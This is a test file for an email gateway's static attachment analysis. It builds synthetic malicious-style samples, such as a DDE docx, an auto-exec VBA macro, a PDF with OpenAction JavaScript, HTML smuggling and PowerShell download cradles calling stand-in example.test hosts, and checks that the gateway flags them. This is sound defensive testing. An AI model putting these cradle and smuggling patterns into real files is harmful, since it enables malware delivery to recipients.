import * as corpus from '@email-gateway/attachment-corpus';
import {
  buildCfb,
  buildDocx,
  buildPdf,
  buildZip,
  vbaStorage,
} from '@email-gateway/static-analysis/test-support';
import { beforeAll, describe, expect, it } from 'vitest';
import type { InspectLimits, StaticContent, StaticLimits } from '../content';
import { BUNDLED_RULES_DIR } from './bundle';
import { inspectBytes } from './inspect';
import { StaticRun, staticFormatType } from './static';
import { type YaraEngine, YaraXScanner } from './yara-scanner';

/**
 * In-round static analysis in the inspector (step ATP-3 SA2, SA4): synthetic samples built at test
 * time with the static-analysis package's builders (no real malware; EICAR only from the corpus).
 */

const STATIC: StaticLimits = {
  maxBytes: 16_777_216,
  maxEntries: 20,
  maxTotalBytes: 67_108_864,
  budgetMs: 5_000,
  inflateBytes: 33_554_432,
};
const LIMITS: InspectLimits = {
  archiveMaxDepth: 3,
  archiveMaxEntries: 1000,
  maxEntryBytes: 26_214_400,
  maxDecompressedBytes: 104_857_600,
  maxCompressionRatio: 100,
  maxEntryFindings: 20,
  yaraTimeoutMs: 10_000,
  cpuSeconds: 10,
  maxRssMb: 384,
  static: STATIC,
};

let yara: YaraEngine;
beforeAll(() => {
  yara = new YaraXScanner(BUNDLED_RULES_DIR, 10_000);
});

const inspect = (bytes: Buffer, staticLimits: Partial<StaticLimits> = {}) =>
  inspectBytes(bytes, { ...LIMITS, static: { ...STATIC, ...staticLimits } }, yara);

const codesOf = (content: StaticContent | null, scope = 'attachment', kind?: string): string[] =>
  (content?.analyses ?? [])
    .filter((a) => a.scope === scope && (kind === undefined || a.kind === kind))
    .flatMap((a) => a.findings.map((f) => f.code))
    .sort();

const ddeDocx = (): Buffer =>
  buildDocx({
    'word/document.xml':
      '<w:document><w:body><w:p><w:r><w:instrText> DDEAUTO c:\\\\windows\\\\system32\\\\cmd.exe "/c calc"</w:instrText></w:r></w:p></w:body></w:document>',
  });

describe('in-round static analysis (step ATP-3 SA2)', () => {
  it('analyses a PDF with an OpenAction JavaScript as the attachment format', async () => {
    const pdf = buildPdf([
      '<< /Type /Catalog /OpenAction 2 0 R >>',
      '<< /S /JavaScript /JS (app.alert\\(1\\)) >>',
    ]);
    const result = await inspect(pdf);
    expect(result.inspectorVersion).toBe('att-inspect/2');
    expect(result.static).toMatchObject({
      analyzerVersion: 'sandbox-static/1',
      partial: false,
      partialReasons: [],
    });
    expect(result.static?.analyses).toEqual([
      expect.objectContaining({ scope: 'attachment', kind: 'format', format: 'pdf' }),
    ]);
    expect(codesOf(result.static)).toEqual(
      expect.arrayContaining(['static.pdf_javascript', 'static.pdf_open_action_js']),
    );
  });

  it('analyses OOXML (DDE, external template) at the attachment, never its parts', async () => {
    const dde = await inspect(ddeDocx());
    expect(dde.type.detected).toBe('ooxml_word');
    expect(codesOf(dde.static)).toContain('static.office_dde');
    // The parts of the OOXML container are not analysed one by one.
    expect(dde.static?.analyses.map((a) => a.scope)).toEqual(['attachment']);
    const template = await inspect(
      buildDocx({
        'word/document.xml':
          '<w:document><w:body><w:p><w:r><w:t>Invoice</w:t></w:r></w:p></w:body></w:document>',
        'word/_rels/settings.xml.rels':
          '<?xml version="1.0"?><Relationships><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="https://templates.example.test/t.dotm" TargetMode="External"/></Relationships>',
      }),
    );
    expect(codesOf(template.static)).toContain('static.office_external_template');
  });

  it('analyses an OLE document with auto-exec VBA', async () => {
    const doc = buildCfb([
      { name: 'WordDocument', type: 'stream', data: Buffer.alloc(600, 1) },
      {
        name: 'Macros',
        type: 'storage',
        children: [
          vbaStorage(
            'Sub AutoOpen()\r\n  Dim s\r\n  Set s = CreateObject("WScript.Shell")\r\n  s.Run "calc"\r\nEnd Sub\r\n',
          ),
        ],
      },
    ]);
    const result = await inspect(doc);
    expect(result.type.detected).toBe('ole_office');
    expect(codesOf(result.static)).toEqual(
      expect.arrayContaining(['static.office_auto_exec_shell', 'static.office_macro']),
    );
  });

  it('analyses HTML smuggling as markup format', async () => {
    const html = Buffer.from(
      `<!doctype html><html><body><script>var b = new Blob([atob(x)]); var a = document.createElement('a'); a.href = URL.createObjectURL(b); a.download = 'invoice.zip'; a.click();</script></body></html>`,
    );
    const result = await inspect(html);
    expect(result.type.detected).toBe('html');
    expect(codesOf(result.static)).toContain('static.html_smuggling');
  });

  it('analyses a text-like file twice (script and markup) for the mapper to choose', async () => {
    const ps1 = Buffer.from(
      "$c = New-Object Net.WebClient\n$c.DownloadString('http://cradle.example.test/a') | iex\n",
    );
    const text = await inspect(ps1);
    expect(text.type).toMatchObject({ detected: 'text', textLike: true });
    expect(text.static?.analyses.map((a) => a.kind)).toEqual(['script']);
    expect(codesOf(text.static, 'attachment', 'script')).toContain('static.script_download_cradle');
    const markupText = await inspect(
      Buffer.from('just text <form action="https://x.example.test/"><input type=password></form>'),
    );
    expect(markupText.type.detected).toBe('text');
    expect(markupText.static?.analyses.map((a) => a.kind).sort()).toEqual(['markup', 'script']);
  });

  it('analyses the members of a plain archive, scoped by index path (zip holding a DDE docx)', async () => {
    const zip = buildZip([
      { name: 'readme.txt', data: Buffer.from('hello') },
      { name: 'invoice.docx', data: ddeDocx() },
      {
        name: 'run.ps1',
        data: Buffer.from(
          "IEX (New-Object Net.WebClient).DownloadString('http://c.example.test/')",
        ),
      },
    ]);
    const result = await inspect(zip);
    expect(result.type.detected).toBe('zip');
    // The zip itself is not format-analysed; the docx and the script entry are.
    expect(result.static?.analyses.map((a) => [a.scope, a.kind, a.format])).toEqual([
      ['1', 'format', 'ooxml'],
      ['2', 'format', 'script'],
    ]);
    expect(codesOf(result.static, '1')).toContain('static.office_dde');
    expect(codesOf(result.static, '2')).toContain('static.script_download_cradle');
  });

  it('marks partial analyses by budget: entries, bytes, total bytes and time', async () => {
    const zip = buildZip(
      Array.from({ length: 4 }, (_, i) => ({
        name: `s${String(i)}.ps1`,
        data: Buffer.from(`Write-Host ${String(i)}`),
      })),
    );
    const entries = await inspect(zip, { maxEntries: 2 });
    expect(entries.static).toMatchObject({ partial: true, partialReasons: ['entries'] });
    expect(entries.static?.analyses).toHaveLength(2);
    const pdf = buildPdf(['<< /Type /Catalog >>', `<< /Pad (${'x'.repeat(4096)}) >>`]);
    const bytes = await inspect(pdf, { maxBytes: 1024 });
    expect(bytes.static).toMatchObject({ partial: true, partialReasons: ['bytes'], analyses: [] });
    const total = await inspect(zip, { maxTotalBytes: 20, maxBytes: 20 });
    expect(total.static?.partialReasons).toEqual(['bytes']);
    let clock = 0;
    const run = new StaticRun({ ...STATIC, budgetMs: 10 }, () => {
      clock += 15;
      return clock;
    });
    run.entry(Buffer.from('Write-Host 1'), '0', 'script_ps1');
    run.entry(Buffer.from('Write-Host 2'), '1', 'script_ps1');
    expect(run.result()).toMatchObject({ partial: true, partialReasons: ['time'] });
    expect(run.result().analyses).toHaveLength(1);
  });

  it('skips images, archives and unknown types and is off without static limits', async () => {
    expect(staticFormatType('png')).toBe(false);
    expect(staticFormatType('zip')).toBe(false);
    expect(staticFormatType('unknown')).toBe(false);
    expect(staticFormatType('text')).toBe(false);
    expect(staticFormatType('pe_executable')).toBe(true);
    const eicar = await inspect(Buffer.from(corpus.eicar()));
    expect(eicar.static?.analyses ?? []).toHaveLength(
      eicar.type.detected === 'text' && eicar.type.textLike ? 1 : 0,
    );
    const off = await inspectBytes(corpus.pdfLike(), { ...LIMITS, static: null }, yara);
    expect(off.static).toBeNull();
  });
});
